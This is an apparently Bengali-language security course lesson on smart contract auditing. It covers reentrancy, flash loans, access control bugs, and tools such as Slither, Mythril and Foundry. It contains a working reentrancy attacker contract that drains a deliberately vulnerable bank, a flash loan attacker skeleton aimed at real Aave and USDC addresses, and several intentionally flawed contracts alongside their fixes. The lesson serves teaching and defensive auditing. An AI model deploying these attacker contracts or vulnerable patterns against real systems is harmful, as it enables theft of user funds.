# ক্লাস ২৪: Blockchain & Web3 Security — Smart Contract Auditing, Reentrancy, Flash Loans ⛓️

> **লেভেল:** Expert | **সময়:** ৯ ঘণ্টা | **পূর্বশর্ত:** Python/JavaScript, basic blockchain knowledge

---

## 🎯 এই ক্লাসে যা শিখব

- Blockchain ও Ethereum basics (security perspective)
- Smart contract vulnerabilities overview
- Reentrancy attack (The DAO hack — $60M)
- Integer overflow/underflow
- Access control vulnerabilities
- Flash loan attacks
- Front-running / MEV (Maximal Extractable Value)
- Auditing tools: Slither, Mythril, Foundry
- Real-world DeFi hack analysis

---

## ⛓️ Blockchain Security Basics

```
ETHEREUM SECURITY MODEL:
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

Smart Contract:
• Code deployed on blockchain — IMMUTABLE once deployed!
• Anyone can call public functions
• Bugs = permanent, exploitable

Transactions:
• Sender (msg.sender) can be any address
• ETH value (msg.value) can be 0 or any amount
• Gas: limits computation (but not all attacks!)

Blockchain transparency:
• ALL transactions public on Etherscan
• Contract code visible (if verified)
• Attacker can analyze pending txs (mempool)

Common bug classes:
1. Reentrancy            → The DAO ($60M, 2016)
2. Integer overflow      → BEC Token ($170M, 2018)
3. Access control        → Parity Wallet ($30M, 2017)
4. Flash loan attack     → Multiple DeFi protocols ($100M+)
5. Price oracle manipulation → $100M+ across protocols
6. Front-running         → MEV bots drain users
```

---

## 🔄 Reentrancy Attack

```solidity
// ═══════════════════════════════════════════════
// REENTRANCY — Classic smart contract vulnerability
// ═══════════════════════════════════════════════

// VULNERABLE CONTRACT:
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract VulnerableBank {
    mapping(address => uint) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    // VULNERABLE withdraw function:
    function withdraw() public {
        uint amount = balances[msg.sender];
        require(amount > 0, "No balance");

        // BUG: send ETH BEFORE updating balance!
        // Attacker's fallback can call withdraw() again!
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success, "Transfer failed");

        balances[msg.sender] = 0;  // Too late!
    }

    function getBalance() public view returns (uint) {
        return address(this).balance;
    }
}

// ─────────────────────────────────────────────
// ATTACKER CONTRACT:
// ─────────────────────────────────────────────
contract ReentrancyAttacker {
    VulnerableBank public target;
    uint public attackAmount;

    constructor(address _target) {
        target = VulnerableBank(_target);
    }

    // Step 1: Deposit ETH to get a balance:
    function attack() public payable {
        attackAmount = msg.value;
        target.deposit{value: msg.value}();
        target.withdraw();  // Trigger the loop!
    }

    // Step 2: Fallback called when ETH arrives:
    // Immediately calls withdraw() AGAIN before balance is zeroed!
    receive() external payable {
        if (address(target).balance >= attackAmount) {
            target.withdraw();   // Reenter! Drain drain drain!
        }
    }

    // Collect stolen funds:
    function collectFunds() public {
        payable(msg.sender).transfer(address(this).balance);
    }
}

// ─────────────────────────────────────────────
// FIXED CONTRACT (Checks-Effects-Interactions):
// ─────────────────────────────────────────────
contract SecureBank {
    mapping(address => uint) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    // SECURE: Update state BEFORE external call!
    function withdraw() public {
        uint amount = balances[msg.sender];
        require(amount > 0, "No balance");

        balances[msg.sender] = 0;  // Update first!

        (bool success, ) = msg.sender.call{value: amount}("");
        require(success, "Transfer failed");
    }
}

// OR use ReentrancyGuard from OpenZeppelin:
import "@openzeppelin/contracts/security/ReentrancyGuard.sol";

contract SecureBank2 is ReentrancyGuard {
    mapping(address => uint) public balances;

    function withdraw() public nonReentrant {  // Mutex lock!
        uint amount = balances[msg.sender];
        balances[msg.sender] = 0;
        payable(msg.sender).transfer(amount);
    }
}
```

---

## ⚡ Flash Loan Attacks

```solidity
// ═══════════════════════════════════════════════
// FLASH LOAN — Borrow unlimited ETH, use, repay in 1 TX!
// If not repaid → entire transaction reverts (no risk!)
// ═══════════════════════════════════════════════

/*
Flash Loan Attack Flow:
1. Borrow $10M USDC (flash loan from Aave/dYdX)
2. Manipulate price on DEX (dump tokens → price drops)
3. Buy cheap assets at manipulated low price
4. Restore price / exit positions
5. Repay flash loan + fee
6. Keep profit!

Famous attacks:
• bZx: $350K profit in 2020
• Harvest Finance: $34M in 2020
• Pancake Bunny: $45M in 2021
• Euler Finance: $197M in 2023
*/

// Simple flash loan attack example (Aave v3):
interface IFlashLoanReceiver {
    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata params
    ) external returns (bool);
}

interface IPool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata interestRateModes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

contract FlashLoanAttacker is IFlashLoanReceiver {

    IPool public aavePool = IPool(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
    address public USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;

    function attack() external {
        address[] memory assets = new address[](1);
        assets[0] = USDC;

        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 10_000_000 * 10**6;  // $10M USDC

        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;  // no debt — must repay in same tx!

        // Trigger flash loan:
        aavePool.flashLoan(
            address(this),
            assets, amounts, modes,
            address(this),
            "",   // params for our logic
            0
        );
    }

    // Called by Aave with the borrowed funds:
    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata params
    ) external override returns (bool) {
        // HERE: we have $10M USDC for free!
        // DO EVIL:
        // 1. Manipulate oracle price
        // 2. Liquidate undercollateralized positions
        // 3. Arbitrage across DEXes

        // Repay flash loan + fee before function returns:
        uint256 amountOwed = amounts[0] + premiums[0];
        IERC20(assets[0]).approve(address(aavePool), amountOwed);

        return true;  // Repaid → transaction succeeds!
    }
}
```

---

## 🔍 Smart Contract Auditing Tools

```bash
# ═══════════════════════════════════════════════
# SLITHER — Static analysis for Solidity
# ═══════════════════════════════════════════════
pip install slither-analyzer
pip install solc-select
solc-select install 0.8.20
solc-select use 0.8.20

# Analyze a contract:
slither VulnerableBank.sol

# Output like:
# VulnerableBank.withdraw() (VulnerableBank.sol#12-19):
#   Reentrancy in VulnerableBank.withdraw():
#   External calls: (success) = msg.sender.call{value: amount}("")
#   State variables written after call: balances[msg.sender] = 0
#   Reference: https://github.com/crytic/not-so-smart-contracts/tree/reentrance

# Slither detectors:
slither contract.sol --detect reentrancy-eth,arbitrary-send,unprotected-upgrade

# Slither for entire project:
slither . --solc-remaps "@openzeppelin=node_modules/@openzeppelin"

# ═══════════════════════════════════════════════
# MYTHRIL — Symbolic execution
# ═══════════════════════════════════════════════
pip install mythril

# Analyze contract:
myth analyze VulnerableBank.sol --solv 0.8.20

# Analyze deployed contract on mainnet:
myth analyze -a 0xContractAddress \
    --rpc https://mainnet.infura.io/v3/YOUR_KEY

# ═══════════════════════════════════════════════
# FOUNDRY — Testing framework
# ═══════════════════════════════════════════════
# Install:
curl -L https://foundry.paradigm.xyz | bash
foundryup

# Write invariant fuzz tests:
# test/ReentrancyTest.t.sol:
cat > test/BankTest.t.sol << 'SOL'
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../src/VulnerableBank.sol";
import "../src/ReentrancyAttacker.sol";

contract BankTest is Test {
    VulnerableBank public bank;
    ReentrancyAttacker public attacker;

    function setUp() public {
        bank = new VulnerableBank();
        attacker = new ReentrancyAttacker(address(bank));

        // Fund the bank (simulate other users):
        vm.deal(address(this), 100 ether);
        bank.deposit{value: 10 ether}();
    }

    function testReentrancyAttack() public {
        uint256 initialBankBalance = address(bank).balance;
        uint256 attackFunds = 1 ether;

        // Attack with 1 ETH:
        vm.deal(address(attacker), attackFunds);
        attacker.attack{value: attackFunds}();

        console.log("Bank after:", address(bank).balance);
        console.log("Attacker profit:", address(attacker).balance - attackFunds);

        // Bank should be drained:
        assertEq(address(bank).balance, 0, "Reentrancy not exploited!");
    }
}
SOL

# Run test:
forge test -vvvv
```

---

## 📊 Access Control Vulnerabilities

```solidity
// ═══════════════════════════════════════════════
// ACCESS CONTROL BUGS
// ═══════════════════════════════════════════════

// 1. Missing access control (anyone can call admin functions):
contract VulnerableToken {
    address public owner;
    mapping(address => uint) public balances;

    constructor() { owner = msg.sender; }

    // BUG: No onlyOwner modifier!
    function mint(address to, uint amount) public {
        balances[to] += amount;  // Anyone can mint unlimited tokens!
    }
}

// Fix:
modifier onlyOwner() {
    require(msg.sender == owner, "Not owner");
    _;
}
function mint(address to, uint amount) public onlyOwner { ... }

// 2. tx.origin vs msg.sender confusion:
contract VulnerableWallet {
    address public owner;
    constructor() { owner = msg.sender; }

    // BUG: tx.origin = original tx sender, not immediate caller!
    // Phishing: victim calls malicious contract → malicious calls this
    // → tx.origin == victim → passes check!
    function transfer(address to, uint amount) public {
        require(tx.origin == owner);  // VULNERABLE!
        payable(to).transfer(amount);
    }
    // Fix: use msg.sender instead of tx.origin
}

// 3. Unprotected initializer (proxy contracts):
contract VulnerableProxy {
    address public implementation;
    address public admin;
    bool public initialized;

    // BUG: Anyone can call initialize() if not locked!
    function initialize(address _admin) public {
        // Missing: require(!initialized);
        admin = _admin;  // Attacker can become admin!
    }
}
```

---

## 🎯 Real-World Audit Workflow

```bash
# ═══════════════════════════════════════════════
# SMART CONTRACT AUDIT METHODOLOGY
# ═══════════════════════════════════════════════

# 1. Scope definition:
# → Which contracts? Which commit hash?
# → Deployed addresses? Test suite coverage?

# 2. Manual review checklist:
cat << 'EOF'
AUDIT CHECKLIST:
[ ] Reentrancy: external calls before state updates?
[ ] Access control: onlyOwner on sensitive functions?
[ ] Integer math: using SafeMath or Solidity >0.8?
[ ] Oracle manipulation: price from single DEX pool?
[ ] Flash loan: can flashloan manipulate state?
[ ] Front-running: sensitive operations exploitable in mempool?
[ ] Unchecked return values: transfer() vs call()?
[ ] tx.origin vs msg.sender?
[ ] Delegatecall safety: storage slot collisions?
[ ] Upgradeable: initializer protection?
[ ] DoS: unbounded loops / gas limits?
[ ] Timestamp dependence: block.timestamp used for randomness?
[ ] randomness: block.* used for RNG? → miner manipulable!
EOF

# 3. Tools:
slither . && mythril . && echidna .  # Run all static/dynamic analyzers

# 4. PoC exploit (Foundry):
forge test --match-test testReentrancy -vvvv

# 5. Bug report format:
# Title, Severity (Critical/High/Medium/Low/Info)
# Impact, Proof of Concept, Recommendation

# Audit platforms with bounties:
# → Code4rena (contests)
# → Sherlock (contests + guaranteed payouts)
# → Immunefi (bug bounty $1K-$10M!)
# → HackerOne Web3 programs
```

---

## ✅ চেকলিস্ট

- [ ] Reentrancy vulnerable contract লিখে Foundry দিয়ে exploit করেছি
- [ ] Slither দিয়ে vulnerability scan করেছি
- [ ] Flash loan attack flow বুঝেছি
- [ ] Access control bug (missing modifier) identify করেছি
- [ ] tx.origin vs msg.sender পার্থক্য বুঝেছি
- [ ] Mythril দিয়ে symbolic execution করেছি
- [ ] Audit checklist দিয়ে একটি sample contract review করেছি
- [ ] Immunefi bug bounty program সম্পর্কে জেনেছি
